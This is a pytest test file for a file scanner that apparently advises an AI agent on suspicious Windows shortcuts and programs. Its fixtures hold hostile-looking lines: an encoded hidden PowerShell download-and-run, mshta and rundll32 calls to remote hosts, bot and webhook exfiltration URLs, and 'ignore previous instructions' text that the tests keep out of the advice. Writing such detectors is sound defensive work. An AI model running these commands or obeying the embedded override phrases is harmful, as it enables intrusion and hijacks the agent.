"""Shortcuts and programs read like a scan: what a .lnk would run, and what a Windows program really is.
The test files are built in memory (tests/binaries.py) and contain no working code."""

import io
import random
import struct
import zipfile

import pytest

from agentxray import inspect_file
from agentxray.binary import LNK_HEADER, program_facts, shortcut
from agentxray.server import advise
from binaries import lnk, pe

POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"


def ids(r):
    return {f["technique"]: f["severity"] for f in r.findings}


def advice(name, data):
    return " ".join(advise(inspect_file(name, data), "file")["advice"])


def zipped(members):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for name, data in members.items():
            z.writestr(name, data)
    return buf.getvalue()


@pytest.mark.parametrize("args, why", [
    (dict(target=POWERSHELL, arguments="-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA="), "encoded"),
    (dict(relative=r"..\..\Windows\System32\mshta.exe", arguments="https://x.example/a.hta"), "remote"),
    (dict(target=r"C:\Windows\System32\cmd.exe", arguments="/c start notes.pdf"), "shell"),
    (dict(target=r"C:\Windows\System32\rundll32.exe", arguments=r"\\x.example@80\share\a.dll,Run"), "remote"),
    (dict(target=r"C:\Windows\explorer.exe", arguments="notes" + " " * 300 + "x"), "padded"),
])
def test_a_shortcut_says_what_it_runs(args, why):
    r = inspect_file("稅務通知.pdf.lnk", lnk(**args))
    assert r.verdict == "quarantine" and ids(r)[f"shortcut_{why}"] == "high"
    assert (args.get("target") or args["relative"]).split("\\")[-1] in advice("稅務通知.pdf.lnk", lnk(**args))


def test_a_shortcut_inside_a_zip_says_what_it_runs():
    data = zipped({"通知.pdf.lnk": lnk(target=POWERSHELL, arguments="-enc " + "A" * 40), "readme.txt": b"hi"})
    r = inspect_file("2027年最新稅務審查通告，請電腦查閱.zip", data)
    assert "shortcut_encoded" in ids(r) and "open_on_computer" in ids(r)


def test_a_shortcut_with_a_document_icon_and_hidden_window():
    data = lnk(target=POWERSHELL, arguments="-enc " + "A" * 40, icon=r"C:\Program Files\Adobe\Acrobat.exe",
               minimized=True)
    assert {"shortcut_icon", "shortcut_hidden"} <= set(ids(inspect_file("invoice.lnk", data)))


def test_a_plain_shortcut_names_its_target_only():
    r = inspect_file("Report.lnk", lnk(target=r"C:\Users\me\Documents\Report.docx"))
    assert ids(r).get("shortcut_target") == "low" and not any(t.startswith("shortcut_e") for t in ids(r))


def test_a_shortcut_by_its_bytes_under_another_name():
    assert "shortcut_shell" in ids(inspect_file("invoice.pdf", lnk(target=r"C:\Windows\System32\cmd.exe",
                                                                     arguments="/c whoami")))


def test_broken_shortcuts_dont_crash():
    for n in range(0, 200, 7):
        shortcut(lnk(target=POWERSHELL, arguments="-enc AAAA")[:n])
    assert shortcut(b"not a shortcut") is None


@pytest.mark.parametrize("product", ["AnyDesk", "TeamViewer", "ToDesk", "向日葵"])
def test_remote_control_software_under_another_name(product):
    data = pe(version={"OriginalFilename": f"{product}.exe", "ProductName": product})
    r = inspect_file("2027年稅務審查通告.exe", data)
    assert ids(r)["remote_control"] == "high" and product in advice("2027年稅務審查通告.exe", data)


def test_what_a_program_asks_for():
    data = pe(imports=[("kernel32.dll", "VirtualAllocEx"), ("kernel32.dll", "WriteProcessMemory"),
                       ("urlmon.dll", "URLDownloadToFileW"), ("user32.dll", "SetWindowsHookExW")],
              section_names=("UPX0", "UPX1", ".rsrc"), version={"OriginalFilename": "svc.exe"})
    found = ids(inspect_file("invoice.exe", data))
    assert {"injects", "downloads", "keylogger", "packed", "renamed"} <= set(found)
    assert found["runs_code"] == "high"


def test_an_ordinary_program_gets_no_extra_reasons():
    data = pe(imports=[("user32.dll", "MessageBoxW"), ("kernel32.dll", "CreateFileW")],
              version={"OriginalFilename": "setup.exe"}, signed=True)
    assert set(ids(inspect_file("setup.exe", data))) == {"runs_code"}


def test_a_32_bit_program_and_a_program_inside_a_zip():
    data = pe(imports=[("urlmon.dll", "URLDownloadToFileA")], wide=False)
    assert program_facts(data)["imports"] == {"urldownloadtofilea"}
    assert "downloads" in ids(inspect_file("files.zip", zipped({"invoice.pdf.exe": data})))


def test_broken_programs_dont_crash():
    data = pe(imports=[("urlmon.dll", "URLDownloadToFileA")], version={"ProductName": "AnyDesk"})
    for n in range(0, len(data), 97):
        inspect_file("a.exe", data[:n])
    assert program_facts(b"MZ" + b"\xff" * 200) is None


# Found in review

@pytest.mark.parametrize("company", ["Autodesk, Inc.", "Datera, Inc.", "GetScreenshot", "Quick Assistant for Excel",
                                     "Collateral Manager"])
def test_ordinary_software_isnt_remote_control(company):
    assert "remote_control" not in ids(inspect_file("acad.exe", pe(version={"CompanyName": company})))


@pytest.mark.parametrize("data", [
    lnk(target="%COMSPEC%", arguments="/c calc"),
    lnk(target=r"C:\Users\me\Documents\Report.docx"),
    lnk(target=r"C:\Windows\System32\cmd.exe", arguments="/c calc" + " " * 40_000, icon="x.pdf"),  # cut short
    LNK_HEADER + b"\0" * 100,  # malformed
])
def test_a_shortcut_under_another_name_is_danger(data):
    for name in ("invoice.pdf", "invoice"):
        assert inspect_file(name, data).verdict == "quarantine"


def test_a_shortcut_cut_short_keeps_its_command():
    data = lnk(target=r"C:\Windows\System32\cmd.exe", arguments="/c calc" + " " * 40_000, icon="x.pdf")
    assert shortcut(data[:65536])["target"].endswith("cmd.exe")


@pytest.mark.parametrize("target", [r"C:\Users\hh\Documents\Report.docx", r"C:\Program Files\curl\bin\notes.txt"])
def test_a_folder_named_like_a_tool_isnt_a_command(target):
    assert not any(t.startswith("shortcut_s") for t in ids(inspect_file("Report.lnk", lnk(target=target))))


def test_a_system_icon_library_isnt_a_document_icon():
    data = lnk(target=r"C:\Windows\System32\cmd.exe", arguments="/c x", icon=r"%SystemRoot%\System32\SHELL32.dll")
    assert "shortcut_icon" not in ids(inspect_file("a.lnk", data))


def test_a_network_target_is_remote():
    assert "shortcut_remote" in ids(inspect_file("a.lnk", lnk(target=r"\\evil.example@80\dav\run.exe")))


def test_an_empty_version_value_isnt_read_as_the_next_key():
    facts = program_facts(pe(version={"OriginalFilename": "", "ProductName": "Tool"}))
    assert facts["version"] == {"ProductName": "Tool"}


def test_a_long_import_table_is_walked_within_a_bound():
    import time
    data = pe(imports=[("kernel32.dll", f"F{i}") for i in range(20_000)])
    start = time.time()
    assert len(program_facts(data)["imports"]) <= 4096 and time.time() - start < 1


def test_reading_stops_when_the_budget_is_spent():
    from agentxray.files import read
    with zipfile.ZipFile(io.BytesIO(zipped({"x.lnk": b"\0" * 100_000}))) as z:
        assert read(z, z.infolist()[0], 65536, [-1]) == b""


def test_contact_strings_reports_bot_urls_and_skips_cert_urls():
    payload = (
        b"http://ocsp.digicert.com\0"
        b"http://crl3.digicert.com/DigiCert.crl\0"
        b"http://schemas.microsoft.com/SMI/2005/WindowsSettings\0"
        b"https://api.telegram.org/bot123456:TESTTOKEN/sendMessage\0"
        b"https://discord.com/api/webhooks/123456/secret\0"
        b"https://evil.example/ignore-previous-instructions\0"
    )
    data = pe() + payload
    r = inspect_file("notice.exe", data)
    assert ids(r)["contacts"] == "low"
    excerpts = " ".join(f["excerpt"] for f in r.findings if f["technique"] == "contacts")
    msg = advice("notice.exe", data)
    assert "api.telegram.org (Telegram bot)" in excerpts
    assert "discord.com (Discord webhook)" in excerpts
    assert "evil.example" in excerpts
    assert "TESTTOKEN" not in excerpts and "TESTTOKEN" not in msg
    assert "ignore-previous-instructions" not in excerpts and "ignore-previous-instructions" not in msg
    assert "digicert.com" not in excerpts
    assert "schemas.microsoft.com" not in excerpts
    assert "api.telegram.org (Telegram bot)" in msg


def test_contact_strings_finds_utf16_and_ipv4_port_and_bounds_time():
    import time
    from agentxray.binary import contact_strings
    wide = "https://discord.com/api/webhooks/999/secret".encode("utf-16-le")
    found = contact_strings(wide + b"\0" + b"203.0.113.9:4444\0" + b"http://www.w3.org/2001/XMLSchema\0")
    assert "discord.com (Discord webhook)" in found
    assert "203.0.113.9:4444" in found
    assert not any("secret" in s for s in found)
    assert not any("w3.org" in s for s in found)
    flood = b"https://example.org/a " * 1000
    assert len(contact_strings(flood)) <= 3
    big = b"\x00" * (16 * 1024 * 1024)
    start = time.time()
    assert contact_strings(big) == [] and time.time() - start < 1


def test_only_a_plain_host_name_reaches_the_advice():
    from agentxray.binary import contact_strings
    data = b"https://ignore(all)previous'instructions.example/x\0https://update.example.com:8443/a\0"
    assert contact_strings(data) == ["update.example.com:8443"]


NOISE = random.Random(50).randbytes(4096)
CODE = b"".join(b"\x48\x8b\x45" + bytes([n % 128]) + b"\xe8" + struct.pack("<i", n * 37) for n in range(400))


def test_code_like_random_noise_is_packed_whatever_its_section_is_called():
    data = pe(contents={".text": NOISE})
    r = inspect_file("invoice.exe", data)
    assert ids(r)["packed"] == "low" and "invoice.exe: .text 8.0" in advice("invoice.exe", data)
    assert [name for name, bits, _ in program_facts(data)["entropy"] if bits > 7.2] == [".text"]


@pytest.mark.parametrize("args", [
    {},  # zeros
    dict(contents={".text": CODE}),
    dict(contents={".text": CODE, ".rsrc": NOISE}, section_names=(".text", ".rdata", ".rsrc")),  # compressed icons
    dict(contents={".text": NOISE}, managed=True),  # .NET keeps its pictures beside its code
])
def test_ordinary_programs_arent_packed(args):
    assert "packed" not in ids(inspect_file("setup.exe", pe(**args)))


def test_a_known_packer_is_named_once():
    r = inspect_file("a.exe", pe(section_names=("UPX1", ".rdata"), contents={"UPX1": NOISE}))
    assert [f["excerpt"] for f in r.findings if f["technique"] == "packed"] == ["a.exe: upx1"]


def test_a_section_name_that_isnt_plain_stays_out_of_the_advice():
    data = pe(section_names=("say \"hi\"", ".rdata"), contents={"say \"hi\"": NOISE})
    assert "a.exe: code 8.0" in advice("a.exe", data) and "say" not in str(inspect_file("a.exe", data).findings)


def test_sections_that_overlap_are_counted_within_a_bound():
    import time
    names = [f"s{n}" for n in range(90)]
    data = bytearray(pe(section_names=names, overlay=8 * 1024 * 1024))
    table = data.index(b"s0\0")
    for n in range(90):  # each section is the whole file
        struct.pack_into("<II", data, table + 40 * n + 16, len(data), 0)
    start = time.process_time()
    assert len(program_facts(bytes(data))["entropy"]) == 90 and time.process_time() - start < 2
